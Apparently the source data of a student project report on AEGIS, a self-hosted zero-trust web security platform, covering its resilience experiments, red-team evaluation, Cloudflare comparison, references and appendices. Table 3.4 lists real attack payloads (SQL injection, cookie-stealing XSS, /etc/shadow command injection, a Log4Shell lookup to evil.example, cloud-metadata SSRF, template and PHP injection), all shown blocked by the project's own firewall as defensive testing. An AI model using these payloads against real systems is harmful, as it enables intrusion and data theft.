("TBL", ["Experiment", "Fault injected", "Expected outcome"], [
 ["E1 CDN failover", "Primary edge stopped", "Requests served by the other edge; failover time measured"],
 ["E2 Tamper detection", "Content altered after signing", "Every tampered response rejected"],
 ["E3 Invalid signature", "Forged or untrusted key", "Every forged or untrusted response rejected"],
 ["E4 Replay and downgrade", "Old signed response re-sent", "Stale and rolled-back content refused"],
 ["E5 / E6 Gateway failover", "Active gateway, then its successor, stopped", "Traffic moves to the next gateway; new leader elected"],
 ["E7 Split-brain", "Repeated leadership probes", "At most one leader per term"],
 ["E8 Multi-failure", "Edge and gateway down together", "Service continues while any edge and gateway remain"],
 ["E9 Load test", "High concurrent request load", "No false security rejections; overhead measured"],
 ["E10 Log integrity", "Entry modified, rewritten, deleted", "Every modification detected by the Merkle root"],
], "Table 3.3: The ten resilience and security experiments and their expected outcomes."),
("P", "At the third level, a live verification tool exercises the gateways, firewall, scanner with automatic patching, transparency log and failover on a running deployment and reports the result of each check, and a red-team demonstration launches real injection, scripting, traversal and command-injection attacks at the platform's own vulnerable test application and confirms that they are blocked. The screenshots and figures throughout this report were produced by this running system. The continuous-integration pipeline re-runs the automated suite together with the console build, the Kubernetes and Helm validation and the migration check on every change, so that a regression in any of these is surfaced immediately. One end-to-end resilience experiment is known to be sensitive to scheduling jitter under heavy load and can occasionally require a re-run; this is a property of the timing measurement rather than of the platform's behaviour, and it is reported here transparently."),
("P", "Performance was evaluated as part of the resilience experiments rather than as a separate benchmark. The load experiment (E9) drives the gateway with a high volume of concurrent requests both with and without content verification and records throughput and per-request latency, while the failover experiments (E1, E5 and E6) measure the time for traffic to move to a healthy edge or gateway. On the single laboratory machine described in Section 1.5 the firewall inspection and signature verification added only a small per-request overhead consistent with interactive use, and no legitimate request was ever falsely rejected under load; failover completed within the short, bounded interval configured for health checking. These figures characterise the prototype on one host and are reported as such: absolute throughput and latency would differ on production hardware and across a geographically distributed deployment, and the project does not extrapolate from the laboratory measurement to claims about global scale."),

("S", "3.4.1 End-to-End Red-Team Scenario"),
("P", "To complement the module-level tests with a single, defence-wide demonstration, the platform was started as a three-gateway cluster behind the HAProxy load balancer and exercised by the project's red-team script, which drives the running system over HTTP exactly as an external attacker would. The scenario first establishes a benign baseline \u2014 three ordinary requests, including one whose query legitimately contains the ${...} brace syntax \u2014 and confirms that each is served normally with HTTP 200, showing that the firewall does not over-block. It then launches a battery of seventeen real web attacks drawn from nine families: SQL injection, cross-site scripting, path traversal, operating-system command injection, the Log4Shell JNDI lookup (CVE-2021-44228), server-side request forgery against cloud-metadata endpoints, server-side template injection and PHP code injection. Every attack was answered with HTTP 403 at the gateway before it reached the application. Table 3.4 lists the benign baseline and the attacks with a representative payload and the platform's response."),
("TBL", ["Category", "Representative request", "Response"], [
 ["Benign baseline", "?q=wireless+headphones", "Served (200)"],
 ["Benign baseline", "?note=total is ${amount} due", "Served (200)"],
 ["Benign baseline", "?id=42", "Served (200)"],
 ["SQL injection", "?q=' OR 1=1--", "Blocked (403)"],
 ["SQL injection", "?id=1 UNION SELECT username,password FROM users", "Blocked (403)"],
 ["SQL injection", "?id=1' AND SLEEP(5)--", "Blocked (403)"],
 ["Cross-site scripting", "?q=<script>alert(1)</script>", "Blocked (403)"],
 ["Cross-site scripting", "?q=<img src=x onerror=alert(document.cookie)>", "Blocked (403)"],
 ["Cross-site scripting", "?q=<svg/onload=alert(1)>", "Blocked (403)"],
 ["Path traversal", "?f=../../../../etc/passwd", "Blocked (403)"],
 ["Path traversal", "?f=..\\..\\..\\windows\\win.ini", "Blocked (403)"],
 ["Command injection", "?cmd=;cat /etc/shadow", "Blocked (403)"],
 ["Command injection", "?host=127.0.0.1|id", "Blocked (403)"],
 ["Log4Shell (CVE-2021-44228)", "?x=${jndi:ldap://evil.example/a}", "Blocked (403)"],
 ["Log4Shell (CVE-2021-44228)", "?x=${${lower:j}ndi:dns://evil/a}", "Blocked (403)"],
 ["SSRF (cloud metadata)", "?url=http://169.254.169.254/latest/meta-data/", "Blocked (403)"],
 ["SSRF (cloud metadata)", "?url=gopher://127.0.0.1:6379/_FLUSHALL", "Blocked (403)"],
 ["Template injection (SSTI)", "?name={{7*7}}", "Blocked (403)"],
 ["Template injection (SSTI)", "?name={{self.__class__.__globals__}}", "Blocked (403)"],
 ["Code injection", "?c=<?php system('id'); ?>", "Blocked (403)"],
], "Table 3.4: End-to-end red-team scenario \u2014 benign baseline and seventeen real attacks with the platform's response (17/17 blocked, 3/3 benign served)."),
("P", "Each blocked request was classified by severity and mapped to the corresponding MITRE ATT&CK technique, so that the firewall's output is expressed in the vocabulary a security-operations team already uses; Table 3.5 lists the techniques recorded during the scenario. The rules-based security-operations agent observed the burst of blocked requests from the single source, auto-blocked that address at the network layer and opened an incident, exercising the autonomous-response path from detection to containment. Finally, to show that security and availability hold together, sixty concurrent requests were driven through the load balancer and all sixty were served while the three gateways stayed healthy with gw-1 as the elected leader; in a separate failover check the active gateway was stopped and traffic moved to the next gateway within approximately three tenths of a second with no failed requests. The full, timestamped output of this scenario and of the nineteen-check live verification run is reproduced in Appendix E."),
("TBL", ["Technique", "Name", "Observed in the scenario"], [
 ["T1190", "Exploit Public-Facing Application", "SQL injection, template injection, Log4Shell and SSRF payloads"],
 ["T1059", "Command and Scripting Interpreter", "Operating-system command injection and PHP code injection"],
 ["T1083", "File and Directory Discovery", "Path-traversal attempts to read /etc/passwd and win.ini"],
 ["T1185", "Browser Session Hijacking", "Cross-site scripting payloads targeting the session cookie"],
], "Table 3.5: MITRE ATT&CK techniques recorded by AEGIS during the red-team scenario."),

("S", "3.5 Scope for Future Enhancements"),
("P", "Several enhancements would extend the platform beyond its current scope. These are described here as future work and are not claimed as finished features; a number of items previously listed as future work \u2014 application-layer volumetric protection, security automation, passwordless authentication, observability and cloud-native packaging \u2014 have since been implemented and are described in Section 3.3."),
("LIST", [
 "A geographically distributed edge footprint, so that the signed-CDN path is exercised across real network distance rather than on a single host.",
 "Machine-learning-assisted anomaly detection to complement the signature engine, extending the platform's existing statistical anomaly scoring toward trained models for novel attacks.",
 "A full large-language-model backend for the security-operations agent, which currently runs as a deterministic rules engine when no model is configured.",
 "Network-layer volumetric denial-of-service mitigation below the application layer, to complement the inline application-layer guard now implemented.",
 "Federation of transparency logs across organisations for cross-tenant verifiability.",
 "Expanded mobile response actions and push notifications for the AEGIS Responder application.",
]),

# ===================== CHAPTER 4 =====================
("CH", 4, "Project Management"),

("S", "4.1 Project Plan"),
("P", "The project was planned as a sequence of phases aligned with the iterative methodology described in Section 2.1. The first phase established the multi-tenant data model, authentication and the console shell. The second phase built the gateway cluster and proved automatic failover. The third phase implemented the web application firewall and the vulnerable demonstration target. The fourth phase added the vulnerability scanner with automatic virtual patching. The fifth phase delivered the zero-trust content-delivery network and the transparency log. The sixth phase added the security-operations agent and the mobile responder, and the final phase was dedicated to verification, the red-team demonstration, documentation and this report."),
("P", "Each phase produced a runnable increment that was verified before the next phase began, which kept risk low and ensured that an integrated, working system existed at every milestone rather than only at the end."),

("S", "4.2 Gantt Chart"),
("P", "The schedule of these phases across the project period is shown as a Gantt chart in Figure 4.1. The phases overlap where later work could begin before earlier work was fully complete, for example where firewall development began while the cluster was still being hardened."),
("FIG", "gantt", "Figure 4.1: Gantt chart of the AEGIS project schedule.", 5486400, 3291840),

("S", "4.3 Budget and Cost Estimation"),
("P", "AEGIS is built entirely on free and open-source software, so the project incurred no licensing cost. The realistic cost of building and running the platform is therefore dominated by the computing resources used for development and by the effort invested. An indicative estimate for an academic deployment is given in Table 4.1; all monetary figures are approximate and are provided only to illustrate the order of magnitude."),
("TBL", ["Item", "Basis", "Estimated cost"], [
 ["Software licences", "FastAPI, SQLAlchemy, HAProxy, React, Docker, Caddy (open-source)", "0"],
 ["Development machine", "Existing laptop-class host", "0 (already owned)"],
 ["Container host (optional)", "Single small cloud VM, monthly", "Low (≈ 10–20 USD/month)"],
 ["Android test device", "Existing phone for AEGIS Responder", "0 (already owned)"],
 ["TLS certificates", "Automatically issued by Caddy / Let's Encrypt", "0"],
 ["Developer effort", "One final-year student across the project period", "Academic (in-kind)"],
], "Table 4.1: Indicative budget and cost estimation for AEGIS."),

("S", "4.4 Legal and Ethical Considerations"),
("P", "Because AEGIS includes offensive capabilities in the form of a vulnerability scanner and a red-team demonstration, legal and ethical boundaries were built into the design rather than left to policy. The scanner only acts on applications that a tenant has explicitly registered in its own inventory, and the red-team demonstration attacks only the platform's own intentionally vulnerable test application. No third-party system is ever targeted."),
("P", "The platform processes security telemetry, so data-protection and privacy principles were respected: sensitive values such as credentials and keys are kept out of logs and reports, access is governed by role-based access control, and tenants are strictly isolated. All third-party components are used under their open-source licences. The project is intended for authorised, educational and defensive use, and its design discourages misuse by keeping every action attributable in the tamper-evident audit log."),

# ===================== CHAPTER 5 =====================
("CH", 5, "Project Outcome and Benefits"),

("S", "5.1 Key Achievements"),
("P", "The project delivered a working zero-trust, multi-CDN security platform that meets the goal and objectives set out in Section 1.2. A three-gateway cluster distributes traffic and fails over automatically when a gateway is lost; a web application firewall inspects every request and blocks injection, scripting, traversal and command attacks with severity and MITRE ATT&CK mapping; a vulnerability scanner proves findings with real payloads and installs virtual patches on every gateway; a zero-trust CDN signs and verifies content; and a Merkle transparency log makes the history of events tamper-evident."),
("P", "The platform was also extended with a set of advanced capabilities that align it with current standards and practice: a cross-tenant threat-intelligence and reputation engine with optional external feeds, SOAR automated-response playbooks, passwordless passkey authentication, an inline cluster-wide denial-of-service guard, a live NIST and OWASP compliance dashboard, Prometheus metrics with optional OpenTelemetry tracing, cloud-native Kubernetes and Helm packaging with database migrations and externally managed secrets, and a continuous-integration pipeline. These are described in Section 3.3 and are working, tested parts of the system."),
("P", "These achievements were demonstrated, not merely asserted. A live verification tool exercises the gateways, firewall, scanner with automatic patching, transparency log and failover on a running deployment, and a red-team demonstration launches real web attacks at the platform and confirms that they are blocked; an automated suite of over one hundred and twenty tests and ten resilience experiments covers the behaviour described in Chapter 3. The screenshots and figures in this report were produced by the running system."),

("S", "5.2 Benefits to Stakeholders"),
("P", "For an organisation, AEGIS brings protection, availability, integrity and accountability together in one self-hostable platform, removing the single points of failure and single points of trust that individual products leave in place. For a security administrator, it provides a single console that turns raw events into clear, attributable information and lets policy be applied consistently across the whole cluster. For a security analyst, it accelerates investigation through the operations agent and the mapped, severity-ranked threat view, and it shortens the path from discovering a weakness to patching it. For end-users of the protected applications, it means fewer outages and stronger assurance that the content they receive is authentic."),

("S", "5.3 ROI Analysis"),
("P", "Because the platform is built on free and open-source software, its return on investment is favourable in qualitative terms: the main investment is effort rather than licence fees, and the return is the avoidance of the costs associated with the failures it prevents, namely outages, undetected content tampering, successful web attacks, and the inability to prove what happened after an incident. For an academic or small-organisation setting, where commercial equivalents are often unaffordable, the ability to self-host an integrated system of this kind at near-zero software cost is itself a significant return."),
("P", "The investment is also reusable. The same platform protects multiple tenants, so the effort of building and operating it is amortised across every organisation and application it defends, which improves the return as the platform is applied more widely."),

("S", "5.4 Comparative Evaluation against Cloudflare"),
("P", "To evaluate AEGIS against the kind of integrated commercial platform that inspired it, its capabilities are compared feature by feature with Cloudflare, the most widely used such service, in Table 5.1. Each capability is classified for AEGIS as implemented (working and tested in the current system), partial (present but limited in scope), or planned (identified as future work and not yet built). The comparison is one of capability and architecture, not of scale: AEGIS is a self-hostable prototype and makes no claim to match Cloudflare's global capacity."),
("TBL", ["Capability", "Cloudflare", "AEGIS status"], [
 ["Content delivery network", "Yes (global)", "Partial (multi-edge signed CDN on one host)"],
 ["Signed, verifiable content integrity", "No", "Implemented (Ed25519 signing and verification)"],
 ["Volumetric L3/L4 DDoS absorption", "Yes", "Planned (network-layer not implemented)"],
 ["Application-layer flood / rate limiting", "Yes", "Implemented (inline DDoS guard)"],
 ["Web application firewall", "Yes (managed)", "Implemented (signatures + virtual patching)"],
 ["Automatic virtual patching", "Partial", "Implemented"],
 ["Bot management", "Yes", "Implemented (dedicated detection engine + reputation + anomaly scoring)"],
 ["Authoritative DNS / DNSSEC", "Yes", "Planned (not implemented)"],
 ["TLS termination and ACME certificates", "Yes", "Implemented (Caddy production profile)"],
 ["Zero-trust / signed operator access", "Yes (Access)", "Implemented (RBAC, passkeys, signed mobile commands)"],
 ["Origin protection", "Yes", "Implemented (gateway-fronted; origin not publicly exposed)"],
 ["Threat intelligence / IP reputation", "Yes", "Implemented (with optional external feeds)"],
 ["SOAR automated response", "Partial", "Implemented (playbooks)"],
 ["Deception / honeypot", "No", "Implemented (active-defence decoys)"],
 ["Tamper-evident audit log", "No (provider store)", "Implemented (Merkle transparency log)"],
 ["Multi-tenant management console", "Yes", "Implemented"],
 ["Observability (metrics and tracing)", "Yes", "Implemented (Prometheus + OpenTelemetry)"],
 ["Compliance posture mapping", "Partial", "Implemented (live NIST / OWASP)"],
 ["Outbound alerting and SIEM export", "Yes", "Implemented (alerting + CEF / syslog / JSON-lines export)"],
 ["Security response headers / CSP", "Yes", "Implemented (baseline/strict profiles, nonce-based CSP)"],
 ["API access tokens (stateless JWT / scoped keys)", "Yes (API tokens)", "Implemented (scoped API keys + HS256 JWT)"],
 ["Custom detection rules (policy-as-code)", "Partial (managed rules)", "Implemented (block/monitor rules with dry-run)"],
 ["Signed configuration backup / disaster recovery", "Partial", "Implemented (HMAC-sealed, verified on restore)"],
 ["Self-hostable / data sovereignty", "No", "Implemented"],
], "Table 5.1: Feature-by-feature comparison of AEGIS with Cloudflare, with each AEGIS capability honestly classified as implemented, partial or planned. Scale and global capacity are out of scope for the comparison."),
("P", "The comparison shows that AEGIS already implements the majority of the capabilities for which it was designed, and that in four respects \u2014 signed content integrity, an independently verifiable audit log, built-in deception, and full self-hosting for data sovereignty \u2014 it offers properties that the commercial comparison does not. Where Cloudflare remains clearly ahead is in capabilities that depend on a global network a single-host prototype cannot provide, chiefly volumetric network-layer DDoS absorption and globally distributed authoritative DNS, both of which are recorded honestly as planned rather than claimed. This honest classification is itself a contribution: it separates what the prototype demonstrably does from what a production successor would need to add, and it avoids the overstatement that the project set out to resist."),
("S", "5.5 Recommendations for Future Projects"),
("P", "Future projects building on AEGIS are encouraged to begin, as this project did, with a verification tool, so that every capability can be exercised automatically from the start and claims remain grounded in observed behaviour. Keeping each capability as an independently runnable slice proved valuable and is recommended."),
("P", "Beyond process, the most promising technical directions are those listed in Section 3.5: a distributed edge footprint, machine-learning-assisted anomaly detection, a full language-model backend for the operations agent, network-layer volumetric denial-of-service mitigation to complement the application-layer guard already implemented, and cross-organisation federation of transparency logs. Each of these extends a capability that already exists in the platform rather than starting from scratch."),

("S", "5.6 Conclusion"),
("P", "AEGIS demonstrates that zero-trust request inspection, high availability, signed content delivery and independently verifiable auditing can be combined in one practical, self-hostable platform rather than being left to four disconnected products. By treating every request as untrusted, by running three gateways instead of one, by signing content at the origin and verifying it before delivery, and by recording every decision in a tamper-evident log, the platform removes the single points of failure and single points of trust that undermine conventional web defences."),
("P", "The system was built on mature open-source components, kept within clear legal and ethical boundaries, and verified on a running deployment with a red-team demonstration. It meets the goal and objectives defined at the outset and provides a solid foundation for the future enhancements identified in this report. As a final-year project it has been both a technical undertaking and a demonstration of applied zero-trust security principles learned during the Bachelor of Computer Science (Hons) in Network Technology and Cybersecurity at Lincoln University College."),
]

# ===================== REFERENCES =====================
REFERENCES = [
("REFHEAD", "References"),
("REF", 1, "S. Rose, O. Borchert, S. Mitchell, and S. Connelly, \u201cZero Trust Architecture,\u201d NIST Special Publication 800-207, National Institute of Standards and Technology, Gaithersburg, MD, Aug. 2020."),
("REF", 2, "J. H. Saltzer and M. D. Schroeder, \u201cThe protection of information in computer systems,\u201d Proceedings of the IEEE, vol. 63, no. 9, pp. 1278\u20131308, Sep. 1975."),
("REF", 3, "OWASP Foundation, \u201cOWASP Top 10 \u2013 2021: The Ten Most Critical Web Application Security Risks,\u201d 2021. [Online]. Available: https://owasp.org/Top10/"),
("REF", 4, "OWASP Foundation, \u201cOWASP ModSecurity Core Rule Set (CRS), v3,\u201d 2023. [Online]. Available: https://coreruleset.org/"),
("REF", 5, "A. Razzaq, A. Hur, S. Shahbaz, M. Masood, and H. F. Ahmad, \u201cCritical analysis on web application firewall solutions,\u201d in Proc. IEEE 11th Int. Symp. on Autonomous Decentralized Systems (ISADS), Mexico City, 2013, pp. 1\u20136."),
("REF", 6, "S. Prandl, M. Lazarescu, and D.-S. Pham, \u201cA study of web application firewall solutions,\u201d in Information Systems Security (ICISS 2015), Lecture Notes in Computer Science, vol. 9478, Springer, 2015, pp. 501\u2013510."),
("REF", 7, "The MITRE Corporation, \u201cMITRE ATT&CK\u00ae: A globally-accessible knowledge base of adversary tactics and techniques,\u201d 2024. [Online]. Available: https://attack.mitre.org/"),
("REF", 8, "E. Nygren, R. K. Sitaraman, and J. Sun, \u201cThe Akamai network: A platform for high-performance Internet applications,\u201d ACM SIGOPS Operating Systems Review, vol. 44, no. 3, pp. 2\u201319, Jul. 2010."),
("REF", 9, "W3C, \u201cSubresource Integrity,\u201d W3C Recommendation, 23 Jun. 2016. [Online]. Available: https://www.w3.org/TR/SRI/"),
("REF", 10, "D. J. Bernstein, N. Duif, T. Lange, P. Schwabe, and B.-Y. Yang, \u201cHigh-speed high-security signatures,\u201d Journal of Cryptographic Engineering, vol. 2, no. 2, pp. 77\u201389, 2012."),
("REF", 11, "R. C. Merkle, \u201cA digital signature based on a conventional encryption function,\u201d in Advances in Cryptology \u2014 CRYPTO \u201987, Lecture Notes in Computer Science, vol. 293, Springer, 1988, pp. 369\u2013378."),
("REF", 12, "S. A. Crosby and D. S. Wallach, \u201cEfficient data structures for tamper-evident logging,\u201d in Proc. 18th USENIX Security Symposium, Montreal, 2009, pp. 317\u2013334."),
("REF", 13, "B. Laurie, A. Langley, and E. Kasper, \u201cCertificate Transparency,\u201d RFC 6962, Internet Engineering Task Force, Jun. 2013."),
("REF", 14, "National Institute of Standards and Technology, \u201cSecure Hash Standard (SHS),\u201d FIPS PUB 180-4, Aug. 2015."),
("REF", 15, "D. Ongaro and J. Ousterhout, \u201cIn search of an understandable consensus algorithm,\u201d in Proc. 2014 USENIX Annual Technical Conference, Philadelphia, PA, 2014, pp. 305\u2013319."),
("REF", 16, "Gartner, Inc., \u201cMarket Guide for Security Orchestration, Automation and Response Solutions,\u201d Gartner Research, 2020."),
("REF", 17, "W3C, \u201cWeb Authentication: An API for accessing Public Key Credentials \u2013 Level 2,\u201d W3C Recommendation, 8 Apr. 2021. [Online]. Available: https://www.w3.org/TR/webauthn-2/"),
("REF", 18, "FIDO Alliance, \u201cFIDO2: WebAuthn and CTAP,\u201d 2023. [Online]. Available: https://fidoalliance.org/fido2/"),
("REF", 19, "B. Burns, B. Grant, D. Oppenheimer, E. Brewer, and J. Wilkes, \u201cBorg, Omega, and Kubernetes,\u201d Communications of the ACM, vol. 59, no. 5, pp. 50\u201357, May 2016."),
("REF", 20, "Cloud Native Computing Foundation, \u201cHelm: The package manager for Kubernetes,\u201d 2024. [Online]. Available: https://helm.sh/"),
("REF", 21, "B. Brazil, Prometheus: Up & Running, 2nd ed. Sebastopol, CA: O\u2019Reilly Media, 2022."),
("REF", 22, "B. H. Sigelman et al., \u201cDapper, a large-scale distributed systems tracing infrastructure,\u201d Google Technical Report dapper-2010-1, Apr. 2010."),
("REF", 23, "Cloud Native Computing Foundation, \u201cOpenTelemetry Specification,\u201d 2024. [Online]. Available: https://opentelemetry.io/docs/specs/otel/"),
("REF", 24, "National Institute of Standards and Technology, \u201cThe NIST Cybersecurity Framework (CSF) 2.0,\u201d NIST CSWP 29, Feb. 2024."),
("REF", 25, "OWASP Foundation, \u201cOWASP Application Security Verification Standard (ASVS) 4.0.3,\u201d 2021. [Online]. Available: https://owasp.org/www-project-application-security-verification-standard/"),
("REF", 26, "R. T. Fielding, \u201cArchitectural styles and the design of network-based software architectures,\u201d Ph.D. dissertation, Univ. of California, Irvine, 2000."),
("REF", 27, "FIRST.org, \u201cCommon Vulnerability Scoring System (CVSS) v3.1 Specification,\u201d 2019. [Online]. Available: https://www.first.org/cvss/"),
("REF", 28, "The MITRE Corporation, \u201cCommon Weakness Enumeration (CWE),\u201d 2024. [Online]. Available: https://cwe.mitre.org/"),
("REF", 29, "S. Sidiropoulos, \u201cAbuseIPDB: IP address abuse reporting and reputation,\u201d 2024. [Online]. Available: https://www.abuseipdb.com/"),
("REF", 30, "AT&T Cybersecurity, \u201cAlienVault Open Threat Exchange (OTX),\u201d 2024. [Online]. Available: https://otx.alienvault.com/"),
("REF", 31, "Bitnami, \u201cSealed Secrets for Kubernetes,\u201d 2024. [Online]. Available: https://github.com/bitnami-labs/sealed-secrets"),
("REF", 32, "External Secrets Operator, \u201cExternal Secrets Operator documentation,\u201d 2024. [Online]. Available: https://external-secrets.io/"),
("REF", 33, "P. Cichonski, T. Millar, T. Grance, and K. Scarfone, \u201cComputer Security Incident Handling Guide,\u201d NIST Special Publication 800-61 Revision 2, National Institute of Standards and Technology, Gaithersburg, MD, Aug. 2012."),
("REF", 34, "F. T. Liu, K. M. Ting, and Z.-H. Zhou, \u201cIsolation Forest,\u201d in Proc. 8th IEEE International Conference on Data Mining (ICDM), Pisa, Italy, 2008, pp. 413\u2013422."),
("REF", 35, "European Union Agency for Cybersecurity (ENISA), \u201cENISA Threat Landscape 2023,\u201d ENISA, Oct. 2023. [Online]. Available: https://www.enisa.europa.eu/publications/enisa-threat-landscape-2023"),
("REF", 36, "M. Antonakakis et al., \u201cUnderstanding the Mirai botnet,\u201d in Proc. 26th USENIX Security Symposium, Vancouver, Canada, 2017, pp. 1093\u20131110."),
("REF", 37, "OWASP Foundation, \u201cOWASP API Security Top 10 \u2013 2023,\u201d 2023. [Online]. Available: https://owasp.org/API-Security/editions/2023/en/0x11-t10/"),
("REF", 38, "M. Jones, J. Bradley, and N. Sakimura, \u201cJSON Web Token (JWT),\u201d RFC 7519, Internet Engineering Task Force, May 2015."),
("REF", 39, "D. Hardt, Ed., \u201cThe OAuth 2.0 Authorization Framework,\u201d RFC 6749, Internet Engineering Task Force, Oct. 2012."),
("REF", 40, "L. Spitzner, Honeypots: Tracking Hackers. Boston, MA: Addison-Wesley, 2003."),
("REF", 41, "A. Shostack, Threat Modeling: Designing for Security. Indianapolis, IN: Wiley, 2014."),
("REF", 42, "OWASP Foundation, \u201cOWASP Secure Headers Project,\u201d 2024. [Online]. Available: https://owasp.org/www-project-secure-headers/"),
("REF", 43, "M. West, Ed., \u201cContent Security Policy Level 3,\u201d W3C Working Draft, World Wide Web Consortium, 2024. [Online]. Available: https://www.w3.org/TR/CSP3/"),
("REF", 44, "Cloud Native Computing Foundation, \u201cOpen Policy Agent,\u201d 2024. [Online]. Available: https://www.openpolicyagent.org/"),
("REF", 45, "F. Roth and T. Patzke, \u201cSigma \u2013 Generic Signature Format for SIEM Systems,\u201d SigmaHQ, 2024. [Online]. Available: https://github.com/SigmaHQ/sigma"),
("REF", 46, "M. Swanson, P. Bowen, A. W. Phillips, D. Gallup, and D. Lynes, \u201cContingency Planning Guide for Federal Information Systems,\u201d NIST Special Publication 800-34 Rev. 1, National Institute of Standards and Technology, May 2010."),
("REF", 47, "H. Krawczyk, M. Bellare, and R. Canetti, \u201cHMAC: Keyed-Hashing for Message Authentication,\u201d RFC 2104, Internet Engineering Task Force, Feb. 1997."),
("REF", 48, "OWASP Foundation, \u201cOWASP Top 10 for Large Language Model Applications,\u201d 2025. [Online]. Available: https://genai.owasp.org/llm-top-10/"),
("REF", 49, "F. Pedregosa et al., \u201cScikit-learn: Machine Learning in Python,\u201d Journal of Machine Learning Research, vol. 12, pp. 2825\u20132830, 2011."),
("REF", 50, "C. Kruegel and G. Vigna, \u201cAnomaly detection of web-based attacks,\u201d in Proc. 10th ACM Conference on Computer and Communications Security (CCS), Washington, DC, 2003, pp. 251\u2013261."),
]

# ===================== APPENDICES =====================
APPENDICES = [
("APP", "Appendix A: Application Screenshots"),
("P", "This appendix presents additional screenshots captured from the running AEGIS platform."),
("FIG", "d_orgs", "Figure A.1: Multi-tenant organisations, each fully isolated with its own policy.", 5486400, 3429000),
("FIG", "d_networks", "Figure A.2: Organisation networks and assets with trust levels.", 5486400, 3429000),
("FIG", "d_incidents", "Figure A.3: Security incidents opened automatically, with MITRE ATT&CK mapping and a containment timeline.", 5486400, 3429000),
("FIG", "d_translog", "Figure A.4: The Merkle transparency log with its Ed25519 signed tree head.", 5486400, 3429000),
("FIG", "d_audit", "Figure A.5: The tamper-evident audit trail of administrative actions.", 5486400, 3429000),
("FIG", "d_agent", "Figure A.6: The security-operations agent answering a live question about threats and gateway health.", 5486400, 3429000),
("FIG", "d_scan_detail", "Figure A.7: A completed vulnerability scan with findings, blocked payloads and security score.", 5486400, 3429000),
("FIG", "d_advanced", "Figure A.8: The Advanced Security page, surfacing the eight hardening and integration capabilities \u2014 response headers and Content Security Policy, bot and automation detection, policy-as-code with a live dry-run, SIEM export, scoped service-account keys, stateless access tokens, the operationalised anomaly model and signed backup \u2014 each wired to the live gateway API.", 5486400, 3429000),
("FIG", "d_aidefense", "Figure A.9: The AI-Powered Defense page, showing the four artificial-intelligence capabilities live against the gateway API \u2014 the supervised AI web-application-firewall classifier with its held-out metrics and an evasive SQL-injection payload flagged, the prompt-injection shield detecting an instruction-override attempt, the detection-rule copilot proposing a validated rule with a per-request dry-run, and grounded bilingual triage of a real incident.", 5486400, 3429000),
("FIG", "d_mobile", "Figure A.10: The AEGIS Responder mobile application pairing screen.", 2743200, 5486400),

("APP", "Appendix B: Database Schema"),
("P", "The following is a simplified view of the core AEGIS data model as defined with SQLAlchemy. It shows the principal tables and the relationships that enforce multi-tenancy and record security activity."),
("CODE", """Organization(id, slug, name, sector, tier, waf_mode, color, created_at)
Network(id, org_id -> Organization, name, cidr, trust_level)
Asset(id, network_id -> Network, name, kind, risk)
App(id, org_id -> Organization, slug, name, upstream, waf_mode,
    rate_limit, enabled, public_path)
Scan(id, org_id, target_type, target_id, route, status,
     score, started_at, finished_at)
Finding(id, target_type, target_id, check, severity, cvss, cwe,
        attack, endpoint, param, evidence, fix, status, patch_id)
Threat(id, org_id, signature, severity, mitre_technique,
       source_ip, created_at)
Incident(id, org_id, title, status, mitre, opened_at)
WafBlock(id, org_id, cidr, reason, created_at)
Patch(id, finding_id -> Finding, kind, endpoint, param, note)
AuditEntry(id, actor, action, details, gateway, created_at)
User(id, org_id, username, role, password_hash)
Device(id, org_id, name, public_key, paired_at)"""),

("APP", "Appendix C: API Endpoint (Simplified)"),
("P", "The following simplified excerpt shows the gateway endpoint that starts a vulnerability scan. It illustrates the role check, the multi-tenant guard that refuses targets outside the caller's organisation, and the limit on concurrent scans."),
("CODE", """@router.post(\"/scans\")
async def start_scan(body: ScanBody, request, p = Depends(principal)):
    p.need(\"analyst\")                      # role-based access control
    st = P(request)
    async with st.node.db.sessions() as s:
        obj = await s.get(TARGET_MODELS[body.target_type],
                          body.target_id)
    # multi-tenant guard: target must be in the caller's organisation
    if obj is None or (p.org_id is not None and obj.org_id != p.org_id):
        raise HTTPException(404, \"target not found in your organization\")
    if await _running_scans(st, obj.org_id) >= 3:
        raise HTTPException(429, \"3 scans already running\")
    sid = await st.platform.start_scan(obj.org_id, body.target_type,
                                       body.target_id, body.route,
                                       p.username)
    return {\"scan_id\": sid}"""),

("APP", "Appendix D: Requirements File (requirements.txt)"),
("P", "The core Python dependencies of the AEGIS backend are listed below. The platform deliberately relies on a small set of well-maintained libraries."),
("CODE", "__REQUIREMENTS__"),

("APP", "Appendix E: Evaluation Summary"),
("P", "This appendix reproduces the evidence behind the evaluation reported in Section 3.4. The platform was started as a three-gateway cluster behind the HAProxy load balancer, and the live verification tool was run against it. The tool executed nineteen end-to-end checks against the running system and every one passed. Table E.1 reproduces the checks and the evidence each returned; the figures are taken verbatim from a single run and are not simulated. No password or secret value appears, in keeping with the project's handling of credentials."),
("TBL", ["#", "Live check", "Evidence returned", "Result"], [
 ["1", "Load balancer and gateways answer", "Served by gw-1", "PASS"],
 ["2", "Web console and security headers", "CSP, nosniff, frame-deny, referrer-policy", "PASS"],
 ["3", "Authentication rejects anonymous / wrong password", "Anonymous 401, wrong password 401", "PASS"],
 ["4", "Admin login (HttpOnly session)", "admin (superadmin), HttpOnly session", "PASS"],
 ["5", "Three gateways healthy and a leader elected", "3/3 healthy, leader = gw-1", "PASS"],
 ["6", "Database and multi-tenant data", "SQLite store, 2 isolated tenants", "PASS"],
 ["7", "WAF blocks real attacks (block mode)", "Benign 200; 8/8 attacks 403", "PASS"],
 ["8", "Attacks recorded with MITRE ATT&CK", "27 block events; T1059, T1083, T1185, T1190", "PASS"],
 ["9", "SOC agent auto-blocks the attacker and opens an incident", "Blocked 127.0.0.1/32; incident opened", "PASS"],
 ["10", "Traffic KPIs reach the dashboard", "requests_24h = 41, blocked_24h = 36, posture = 100", "PASS"],
 ["11", "Vulnerability scan and auto-fix (virtual patch)", "14 findings -> 7 virtual patches, 7 verified", "PASS"],
 ["12", "Networks and assets inventory", "7 networks registered", "PASS"],
 ["13", "IP block -> zero-trust policy -> nftables", "Block enforced as an nftables ruleset", "PASS"],
 ["14", "Multi-CDN signed-content verification", "Signed asset via edge-a verified (Ed25519)", "PASS"],
 ["15", "Tamper-evident Merkle log", "Merkle log size 138, signed root", "PASS"],
 ["16", "Audit trail", "99 audited administrative actions", "PASS"],
 ["17", "Security-operations AI agent answers", "Per-gateway health summary returned", "PASS"],
 ["18", "Mobile app API (pair, sign, lockdown, revoke)", "QR pairing; P-256 signed writes; unsigned rejected", "PASS"],
 ["19", "Gateway failover through the load balancer", "gw-1 stopped -> gw-2 in 0.3 s, 0/20 errors", "PASS"],
